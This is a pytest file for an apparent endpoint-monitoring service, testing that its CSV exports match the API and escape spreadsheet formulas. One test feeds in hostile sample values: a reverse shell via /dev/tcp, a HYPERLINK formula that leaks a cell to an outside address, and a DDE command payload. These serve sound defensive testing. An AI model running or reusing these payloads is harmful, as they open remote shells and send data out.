"""CSV export: right rows, and nothing a spreadsheet would run as a formula."""

import csv
import io
from datetime import datetime, timezone

import pytest

from app.main import _csv_cell

from conftest import AUTH, report


def rows(response):
    assert response.status_code == 200
    assert response.headers["content-type"].startswith("text/csv")
    assert "attachment" in response.headers["content-disposition"]
    return list(csv.DictReader(io.StringIO(response.text)))


def test_endpoint_export_matches_the_api(sample_client):
    exported = rows(sample_client.get("/api/export/endpoints.csv"))
    assert [r["hostname"] for r in exported] == [e["hostname"] for e in sample_client.get("/api/endpoints").json()]


def test_process_export_matches_the_api(sample_client):
    exported = rows(sample_client.get("/api/export/suspicious-processes.csv"))
    assert len(exported) == len(sample_client.get("/api/suspicious-processes").json()) > 0


def test_empty_database_exports_only_headers(client):
    assert rows(client.get("/api/export/endpoints.csv")) == []


@pytest.mark.parametrize("text", ["=1+1", "+1", "-1", "@SUM(A1)", "  =1", "\t=1", "\r=1"])
def test_formula_cells_become_text(text):
    assert _csv_cell(text) == "'" + text


@pytest.mark.parametrize("value", ["bash -c id", 0, True, "", "a=b"])
def test_ordinary_cells_are_unchanged(value):
    assert _csv_cell(value) == str(value)


def test_hostile_values_from_a_collector_are_neutralised(client):
    command = '=HYPERLINK("http://192.0.2.1/?x="&A1,"open"), bash -i >& /dev/tcp/192.0.2.1/4444 0>&1'
    body = report(os="=cmd|' /C calc'!A0", processes=[
        {"time": datetime.now(timezone.utc).isoformat(), "name": "bash", "command_line": command}])
    assert client.post("/api/ingest", json=body, headers=AUTH).json()["flagged"] == 1
    assert rows(client.get("/api/export/endpoints.csv"))[0]["os"] == "'=cmd|' /C calc'!A0"
    assert rows(client.get("/api/export/suspicious-processes.csv"))[0]["command_line"] == "'" + command


def test_page_offers_the_table_and_downloads(client):
    page = client.get("/").text
    for part in ('id="endpoints"', 'id="find"', "/api/export/endpoints.csv", "/api/export/suspicious-processes.csv"):
        assert part in page
